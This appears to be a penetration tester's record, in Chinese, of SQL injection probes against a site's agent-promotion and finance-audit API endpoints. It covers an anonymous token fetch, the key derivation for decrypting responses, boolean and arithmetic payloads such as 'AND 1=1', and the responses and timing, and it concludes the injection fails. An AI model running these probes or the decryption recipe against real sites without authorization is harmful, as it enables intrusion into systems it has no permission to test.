## 复现

前置（全部匿名可得）：
```
GET /hall/api/gohal/getSysInfo?siteCode=1932&currency=CNY&language=zh&platformType=web
→ data.token = b2e3d672-9d88-47a7-81b4-9d7ffc62054f
K1 = md5(token + md5(token))[2:18] ，IV = 5421698523412578 ，AES-128-CBC/ZeroPadding
头：siteCode:1932 / currency:CNY / language:zh-CN / x-data-mode:plain + 25 字段设备头（fact 22069）
```

### ① agentId 无引号数值形态（2 端点 × 7 形态）
```
GET /hall/api/agent/promote/config/introduce?siteCode=1932&currency=CNY&language=zh&agentId=<FORM>
GET /hall/api/agent/promote/config/tutorial ?siteCode=1932&currency=CNY&language=zh&agentId=<FORM>
```
| FORM | 响应 |
|---|---|
| 10003（基线） | 200，introduce 15768B 密文 / tutorial 192B 密文，code:1 |
| 10003-0 | 200 / 60B「参数异常」(sha 0ac1f2df4520438a) |
| 10003-1 | 200 / 60B「参数异常」同形 |
| 10003+0 / (10003) / 10003*1 | 200 / 67B「query error」(sha 4b45f7fcf665dea0) |
| 10003 AND 1=1 | 403 / 13B「403 forbidden」(sha 0f9acc04dbac5096) |
| 10003 AND 1=2 | 403 / 13B 同形 |

判读：减号被剥离后按非整数串落参数类型档；`+ ( ) *` 与带引号形态同落 query error；AND 关键字被边缘 WAF 拦且 1=1 与 1=2 零分叉——**数值上下文不成立**。

### ② auditTaskDetail?id 数值布尔
```
GET /hall/api/finance/certify/auditTaskDetail?id=1900000000000000001-0      → 200 / 61B 数据未找到 (sha 59363bedb5de1eb0)
GET /hall/api/finance/certify/auditTaskDetail?id=1900000000000000001 AND 1=1 → 403 / 13B
GET /hall/api/finance/certify/auditTaskDetail?id=1900000000000000001 AND 1=2 → 403 / 13B
```
61B 存在性档未被打破，且与 i29035 的 52 发「数据未找到」档 norm_sha 完全同值。

### ③ 阴性对照
- `agentId=10003` 复发 → 200/192B 密文 code:1 `{"agentId":10003,"agentSource":0,"useDefault":1}`
- 畸形密文打 config/tutorial → 404/9B "Not Found"
- 六档字节级分离：404/9B · 60B · 67B · 403/13B · 61B · 192B

### 时序
各档 elapsed 448~882ms 完全交叠，无时间分叉。

## 结论
agentId（config/introduce、config/tutorial）与 auditTaskDetail?id 的**无引号数值上下文 SQL 注入判负**。结合 i28716 的 14 种带引号形态（布尔对、/**/、注释闭合、双编码、HPP 全落同一 67B query error），agentId 累计 21 形态、auditTaskDetail?id 累计 55 发全部收敛：该注入面在已测参数上写负面情报，别再用引号或数值布尔换维重测。

## 证伪条件
若后续任一参数出现 AND 1=1 与 AND 1=2 两档互异，或等值算术形态（如 10003-0）回到 code:1 业务体，本结论作废。